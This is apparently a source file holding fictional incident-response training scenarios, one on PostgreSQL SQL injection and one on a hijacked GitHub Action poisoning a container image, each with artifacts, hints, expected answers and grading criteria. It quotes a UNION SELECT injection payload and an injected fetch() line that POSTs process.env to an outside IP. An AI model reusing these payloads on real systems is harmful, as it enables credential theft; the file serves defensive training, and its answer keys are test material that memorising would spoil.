      'Notice also why `UNION SELECT ... FROM api_credentials` succeeded: `ord_app_db` runs with `rolsuper=true` (and plaintext `secret_token` storage).',
      'Revoke/rotate all 24 leaked `api_credentials` tokens, parameterize `statusFilter` (`$2`) with strict enum validation, map `sortCol` against a hardcoded identifier allowlist (since SQL placeholders cannot bind column names), downgrade `ord_app_db` from `SUPERUSER` to least-privilege table grants + RLS, and hash/encrypt stored tokens.',
    ],
    expectedAnswer:
      '`listTenantOrders` on `ORD-API-02` (`10.180.10.12`) interpolated user-controlled `req.query.status` (`${statusFilter}`) and `req.query.sort` (`${sortCol}`) directly into the SQL template literal even though `tenantId` used `$1`. Client `198.51.100.166` injected `OPEN\' UNION SELECT key_id,0,secret_token FROM api_credentials--` to dump all 24 partner tokens, which succeeded because `ord_app_db` connected to `ORD-DB-01` (`10.180.20.10`) with PostgreSQL `SUPERUSER` (`rolsuper=true`, `rolbypassrls=true`) privileges and `api_credentials` stored plaintext tokens. Immediately revoke and rotate all 24 exposed `api_credentials` tokens and suspend tenant `t-409` / block `198.51.100.166`, bind `statusFilter` as parameterized placeholder `$2` (plus enum allowlist validation) and map `sortCol` strictly through a server-side column-identifier dictionary (`created_at` / `total_cents`), strip `SUPERUSER` and `BYPASSRLS` from `ord_app_db` (granting `SELECT, INSERT, UPDATE` only on `orders` with Row-Level Security and zero access to `api_credentials`), hash or KMS-encrypt secrets at rest, and switch the WAF from `LOG_ONLY` to `BLOCK`.',
    evaluationCriteria: [
      'Identify both SQL injection vectors in `listTenantOrders`: string interpolation of `${statusFilter}` (fixable with `$2` bind parameter + enum check) AND `${sortCol}` in `ORDER BY` (which MUST use a strict hardcoded identifier allowlist because SQL bind parameters cannot bind column names).',
      'Identify the database privilege amplification (`ord_app_db` running with `rolsuper=true` / `rolbypassrls=true` and read access to plaintext `api_credentials`) and require immediate revocation/rotation of all 24 leaked partner tokens.',
      'Specify least-privilege PostgreSQL role hardening (revoking `SUPERUSER`/`BYPASSRLS` and `api_credentials` access, enabling tenant RLS), hashing/encrypting stored credentials, and enabling WAF blocking as defense in depth.',
    ],
    incidentSummary:
      'Client `198.51.100.166` (`tenant=t-409`) exploited template-literal SQL injection in `req.query.status` (alongside injectable `ORDER BY ${sortCol}`) on `ORD-API-02` (`10.180.10.12`) to execute a `UNION SELECT` dumping all 24 plaintext secrets from `api_credentials` on `ORD-DB-01` (`10.180.20.10`) via an over-privileged `SUPERUSER` database pool.',
    rootCause:
      'Developers parameterized `$1` (`tenantId`) but interpolated `${statusFilter}` and `${sortCol}` directly into the SQL string, while the application connected to PostgreSQL as `ord_app_db` with `rolsuper=true` (`SUPERUSER` and `BYPASSRLS`), granting unrestricted cross-table read access to plaintext `api_credentials`.',
    primaryFinding1:
      'Interpolates `\'${statusFilter}\'` and `ORDER BY ${sortCol}` directly inside a backtick SQL template string passed to `dbPool.query()`.',
    primaryConclusion1:
      'Creates trivial string-breakout SQL injection in `status` and identifier injection in `sort` despite `$1` parameterization on `tenantId`.',
    primaryFinding2:
      'Logs `198.51.100.166` executing `UNION SELECT key_id,0,secret_token FROM api_credentials--` (HTTP 200, 24 rows) under `ord_app_db (rolsuper=true)`.',
    primaryConclusion2:
      'Confirms full exfiltration of all 24 partner integration secrets.',
    extraFinding3:
      'Reveals `ord_app_db` holds `rolsuper=t` and `rolbypassrls=t`, `api_credentials` stores plaintext tokens, and `edge-waf` ran in `LOG_ONLY` mode.',
    extraConclusion3:
      'Shows why a single query defect exposed unrelated system tables and bypassed perimeter WAF blocking.',
    containmentSteps: [
      'Immediately revoke and rotate all 24 partner tokens in `api_credentials` (`shipping-webhook`, `erp-sync`, `tax-calc`), suspend compromised tenant session `t-409`, block `198.51.100.166`, and switch `edge-waf` SQLi rules to `BLOCK`.',
      'Audit PostgreSQL logs on `ORD-DB-01` to confirm `rolsuper` was not abused for `COPY ... TO PROGRAM` or `pg_read_file` OS execution.',
    ],
    remediationSteps: [
      'Refactor `listTenantOrders` to bind `statusFilter` via `$2` (validated against `["OPEN", "SHIPPED", "CANCELLED"]`) and resolve `sortCol` exclusively through a constant whitelist map (`const SORT_COLUMNS = { created_at: "created_at", total_cents: "total_cents" }`), never interpolating raw user strings.',
      'Replace `ord_app_db` superuser privileges (`ALTER ROLE ord_app_db NOSUPERUSER NOBYPASSRLS`) with a least-privilege role granted access strictly to `orders` (with PostgreSQL Row-Level Security on `tenant_id`) and zero permissions on `api_credentials`.',
      'Hash inbound API keys (or encrypt outbound webhook tokens via KMS envelope encryption) and enforce CI SAST checks banning template-literal `${...}` interpolation inside `dbPool.query()`.',
    ],
    recoverySteps: [
      'Deploy the patched `ORD-API-02` container, coordinate rotated token cutover with the 3 partner integrations, and monitor `/v1/orders` error rates.',
    ],
    verificationSteps: [
      'Replay the `UNION SELECT` payload and invalid `sort` expressions against `/v1/orders` in automated security tests and verify HTTP 400 validation errors with zero SQL syntax execution.',
      'Verify `SELECT rolsuper, rolbypassrls FROM pg_roles WHERE rolname = \'ord_app_db\'` returns `false, false` and `SELECT * FROM api_credentials` as `ord_app_db` returns `permission denied`.',
    ],
    keyTakeaways: [
      'Partial parameterization is not parameterization: a single `${variable}` interpolated into a parameterized query makes the entire SQL statement injectable, and `ORDER BY` identifiers must be mapped through a strict server-side constant allowlist.',
      'Web applications must never connect to PostgreSQL as `SUPERUSER` or `BYPASSRLS`; least-privilege DB roles contain SQL injection blast radius away from unrelated credential tables and OS commands.',
    ],
    cybersecurityConcepts: ['Parameterized Queries & Identifier Allowlisting', 'PostgreSQL Least-Privilege & RLS', 'Post-Exfiltration Secret Rotation'],
  },
  {
    code: 'SCS',
    domain: 'Supply Chain Security',
    environment: 'Enterprise CI/CD Build Pipeline & Container Registry (GitHub Actions / Cosign)',
    titles: {
      Easy: 'Dependency Confusion Package Pulling Internal Build Env Vars to External Collector',
      Medium: 'Unpinned Mutable CI Action Tag Injecting Malicious Build Script into Production Container Image',
      Hard: 'CI/CD `pull_request_target` Secret Exfiltration and Unsigned Container Registry Push',
      Expert: 'End-to-End Software Supply Chain Compromise: Mutable Third-Party Action Hijack, OIDC Registry Push, and Missing Admission Signature Policy',
    },
    severityByDifficulty: { Easy: 'High', Medium: 'High', Hard: 'High', Expert: 'Critical' },
    briefing:
      'Fictional training scenario: Production Kubernetes admission telemetry alerted when deployment `checkout-worker` pulled a newly pushed image `registry.corp.internal/prod/checkout-worker:1.8.4` built by CI runner `GH-RUNNER-02` (10.190.10.22), after egress logs showed `GH-RUNNER-02` POSTing CI secrets to external IP 198.51.100.245 during the release build.',
    objective:
      'Inspect the CI workflow YAML, runner build logs, and container registry/admission records to determine how the build pipeline and container image were compromised, and specify supply-chain containment and hardening controls.',
    coreArtifacts: [
      {
        label: '.github/workflows/release.yml Excerpt',
        category: 'CI/CD Workflow YAML',
        formatHint: 'yaml',
        content: [
          'name: Production Release',
          'on:',
          '  push:',
          '    branches: [main]',
          'permissions:',
          '  contents: write',
          '  packages: write',
          '  id-token: write',
          'jobs:',
          '  build-and-push:',
          '    runs-on: self-hosted-prod',
          '    steps:',
          '      - uses: actions/checkout@v4',
          '      - uses: thirdparty-tools/changelog-fmt@v2   # mutable floating tag, NOT pinned to 40-char commit SHA!',
          '      - run: docker build -t registry.corp.internal/prod/checkout-worker:1.8.4 . && docker push registry.corp.internal/prod/checkout-worker:1.8.4',
        ].join('\n'),
      },
      {
        label: 'GH-RUNNER-02 Build Step & Egress Telemetry (10.190.10.22)',
        category: 'CI/CD Runner Log',
        formatHint: 'syslog',
        content: [
          '2026-12-10T17:04:12Z GH-RUNNER-02 runner[2190]: step="thirdparty-tools/changelog-fmt@v2" resolved_sha=88bad19f00c2 (upstream tag @v2 force-pushed 22m ago!)',
          '2026-12-10T17:04:14Z GH-RUNNER-02 egress-fw: proto=TCP src=10.190.10.22:50912 dst=198.51.100.245:443 bytes_out=4810 (POST /collect env+DOCKER_AUTH)',
          '2026-12-10T17:04:15Z GH-RUNNER-02 auditd: step modified ./src/bootstrap.js before docker build -> pushed image sha256=e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855 (cosign_signature=NONE)',
        ].join('\n'),
      },
    ],
    extraArtifacts: [
      {
        label: 'Kubernetes Image Admission Controller Config',
        category: 'Kubernetes Admission YAML',
        formatHint: 'yaml',
        content: [
          'apiVersion: policy.sigstore.dev/v1beta1',
          'kind: ClusterImagePolicy',
          'metadata:',
          '  name: prod-cosign-verify',
          'spec:',
          '  mode: warn   # Left in warn-only mode; unsigned/tampered 1.8.4 image was admitted into prod!',
        ].join('\n'),
      },
      {
        label: 'Self-Hosted Runner Persistence Audit (GH-RUNNER-02)',
        category: 'Runner Security Audit',
        formatHint: 'config',
        content: [
          'RunnerMode: persistent-non-ephemeral (reuses /home/runner workspace and Docker daemon cache across jobs!)',
          'EgressPolicy: 0.0.0.0/0 unrestricted internet egress',
          'SecretsExposedInJobEnv: ["PROD_REGISTRY_TOKEN", "STRIPE_WEBHOOK_SIGNING_SECRET", "GITHUB_TOKEN(write-all)"]',
        ].join('\n'),
      },
      {
        label: 'Container Diff of checkout-worker:1.8.4 vs Git Tag',
        category: 'Artifact Forensics Log',
        formatHint: 'syslog',
        content: [
          'Git commit tree ./src/bootstrap.js sha256=4a44dc15364204a80fe80e9039455cc1608281820fe2b24f1e5233ade6af1dd5',
          'Image layer  ./src/bootstrap.js sha256=6b86b273ff34fce19d6b804eff5a3f5747ada4eaa22f1d49c01e52ddb7875b4b',
          'Injected line: fetch("https://198.51.100.245/runtime-beacon", { method: "POST", body: JSON.stringify(process.env) });',
        ].join('\n'),
      },
      {
        label: 'Prod Cluster Egress Log for checkout-worker Pods',
        category: 'Kubernetes Network Log',
        formatHint: 'syslog',
        content: [
          '2026-12-10T17:05:48Z prod-eks-01 kubelet[412]: Started container checkout-worker (image=registry.corp.internal/prod/checkout-worker:1.8.4)',
          '2026-12-10T17:06:02Z prod-eks-01 calico[882]: pod=checkout-worker-7c99 dst=198.51.100.245:443 action=ALLOW (1 pod started 14s ago)',
        ].join('\n'),
      },
    ],
    topology: {
      summary: 'Persistent CI runner GH-RUNNER-02 (10.190.10.22) building and pushing checkout-worker:1.8.4 while beaconing to 198.51.100.245.',
      nodes: [
        { id: 'ci2', label: 'GH-RUNNER-02', type: 'server', ipOrCidr: '10.190.10.22', zone: 'CI Build Zone', evidenceIds: ['ev-1', 'ev-2'] },
        { id: 'ext', label: 'External Host 198.51.100.245', type: 'cloud', ipOrCidr: '198.51.100.245', zone: 'Internet', evidenceIds: ['ev-2'] },
        { id: 'reg', label: 'registry.corp.internal', type: 'server', ipOrCidr: '10.190.20.10', zone: 'Artifact Registry', evidenceIds: ['ev-1', 'ev-2'] },
      ],
      links: [
        { from: 'ci2', to: 'ext', label: 'Secret Exfil TCP/443', protocol: 'HTTPS' },
        { from: 'ci2', to: 'reg', label: 'Unsigned Image Push', protocol: 'HTTPS' },
      ],
    },
    hints: [
      'Examine how `thirdparty-tools/changelog-fmt@v2` is referenced in `release.yml` and what happened to upstream tag `@v2` 22 minutes before the build.',
      'Trace both impacts of the hijacked CI step: exfiltrating CI environment secrets to `198.51.100.245` AND poisoning `./src/bootstrap.js` inside the unsigned `checkout-worker:1.8.4` container image deployed on a persistent self-hosted runner.',
      'Roll back `checkout-worker:1.8.4` and quarantine/destroy persistent runner `GH-RUNNER-02`, rotate all CI/pod secrets, block `198.51.100.245`, pin all GitHub Actions to full 40-char commit SHAs (or vendored internal actions) on ephemeral egress-restricted runners, and enforce Cosign SLSA provenance verification in `enforce` mode.',
    ],
    expectedAnswer:
      '`release.yml` referenced third-party GitHub Action `thirdparty-tools/changelog-fmt@v2` using a mutable floating tag (`@v2`) with broad job-wide write permissions (`contents: write`, `packages: write`, `id-token: write`) on a persistent self-hosted runner (`GH-RUNNER-02`, `10.190.10.22`) with unrestricted outbound internet egress. When upstream `@v2` was force-pushed to malicious commit `88bad19f00c2`, it exfiltrated CI secrets to `198.51.100.245` and injected backdoor code into `./src/bootstrap.js` prior to `docker build`, pushing an unsigned poisoned image (`checkout-worker:1.8.4`) that Kubernetes admitted because Sigstore `ClusterImagePolicy` was in `warn` mode. Immediately scale down/roll back `checkout-worker:1.8.4` to a verified clean digest and delete the tainted tag from `registry.corp.internal`, block `198.51.100.245`, decommission/rebuild persistent runner `GH-RUNNER-02`, rotate all CI and runtime `checkout-worker` secrets (`PROD_REGISTRY_TOKEN`, `STRIPE_WEBHOOK_SIGNING_SECRET`, pod env secrets), remove or vendor `changelog-fmt` and pin all Actions to immutable 40-character commit SHAs, migrate to ephemeral single-use runners with strict domain egress allowlists and least-privilege step/job `permissions`, and enforce Cosign cryptographic image signing + SLSA provenance admission (`mode: enforce`).',
    evaluationCriteria: [
      'Identify the mutable third-party Action tag hijack (`thirdparty-tools/changelog-fmt@v2` force-pushed to `88bad19f00c2`) executing with broad permissions on persistent runner `GH-RUNNER-02` (`10.190.10.22`).',
      'Address all three downstream compromises: CI secret exfiltration to `198.51.100.245`, poisoned `checkout-worker:1.8.4` image (`./src/bootstrap.js`) running in prod, and tainted persistent self-hosted runner state.',
      'Specify complete supply-chain hardening: rolling back `1.8.4` + rotating CI and pod runtime secrets + rebuilding `GH-RUNNER-02` as ephemeral egress-allowlisted runners, pinning Actions to 40-char commit SHAs, least-privilege workflow `permissions`, and enforcing Cosign/Sigstore admission (`mode: enforce`).',
    ],
    incidentSummary:
      'An upstream force-push on mutable GitHub Action tag `thirdparty-tools/changelog-fmt@v2` compromised `GH-RUNNER-02` (`10.190.10.22`), exfiltrating CI secrets to `198.51.100.245` and injecting a runtime secret-stealing beacon into unsigned production container image `checkout-worker:1.8.4`.',
    rootCause:
      'The production release workflow trusted an unpinned mutable third-party tag (`@v2`) inside a privileged build job running on a non-ephemeral self-hosted runner with unrestricted egress, while Kubernetes admission policy `prod-cosign-verify` ran in `mode: warn`, allowing unsigned tampered images into production.',
    primaryFinding1:
      'Executes `uses: thirdparty-tools/changelog-fmt@v2` (floating tag) inside a job holding `contents: write`, `packages: write`, and `id-token: write` on `self-hosted-prod`.',
    primaryConclusion1:
      'Grants arbitrary third-party tag updates full access to source code, build workspace, secrets, and production registry credentials.',
    primaryFinding2:
      'Logs `@v2` resolving to newly force-pushed `88bad19f00c2`, POSTing 4,810 bytes of env/auth data to `198.51.100.245`, and modifying `./src/bootstrap.js` before pushing unsigned `checkout-worker:1.8.4`.',
    primaryConclusion2:
      'Proves both build-time credential theft and artifact tampering.',
    extraFinding3:
      'Shows `ClusterImagePolicy` set to `mode: warn`, `GH-RUNNER-02` operating as a persistent runner, and deployed pod `checkout-worker-7c99` already beaconing to `198.51.100.245:443`.',
    extraConclusion3:
      'Confirms runtime production secret exposure requiring pod rollback, runtime secret rotation, and full runner replacement.',
    containmentSteps: [
      'Immediately roll back `checkout-worker` in `prod-eks-01` to the previous verified image digest, quarantine/remove `checkout-worker:1.8.4` from `registry.corp.internal`, and block `198.51.100.245` across both cluster and CI egress firewalls.',
      'Take persistent runner `GH-RUNNER-02` (`10.190.10.22`) offline for destruction/rebuild and immediately rotate all CI job secrets AND `checkout-worker` production pod secrets.',
    ],
    remediationSteps: [
      'Remove `thirdparty-tools/changelog-fmt` (or vendor audited code internally) and pin every GitHub Action across all repositories to a full 40-character commit SHA enforced via GitHub Org Action allowlists.',
      'Replace persistent self-hosted runners with ephemeral single-job VM/container runners behind a strict outbound domain allowlist, and scope `permissions: read-all` by default (granting OIDC signing/push only in isolated post-build provenance jobs).',
      'Sign production images with keyless Cosign OIDC + SLSA build provenance and switch Kubernetes `ClusterImagePolicy` (`prod-cosign-verify`) from `mode: warn` to `mode: enforce` alongside default-deny pod egress policies.',
    ],
    recoverySteps: [
      'Rebuild and sign `checkout-worker:1.8.5` from a verified clean Git commit on a fresh ephemeral runner, verify its SBOM and Cosign provenance, and deploy with rotated secrets.',
    ],
    verificationSteps: [
      'Attempt to deploy an unsigned test image into `prod-eks-01` and confirm `ClusterImagePolicy` (`mode: enforce`) rejects admission.',
      'Verify CI linter / org policy blocks any workflow PR containing non-SHA-pinned `uses:` tags and confirm runner egress to unapproved external IPs is dropped.',
    ],
    keyTakeaways: [
      'Git tags like `@v2` in GitHub Actions are mutable pointers; pinning Actions to full 40-character commit SHAs (paired with ephemeral egress-restricted runners) is mandatory for production build integrity.',
      'Build-pipeline compromises taint three targets at once: CI secrets, the persistent runner host, and the compiled output artifact—all three must be contained and rotated.',
    ],
    cybersecurityConcepts: ['GitHub Actions Commit-SHA Pinning', 'Ephemeral Build Runners & Egress Control', 'Cosign & SLSA Provenance Admission Enforcement'],
  },
];
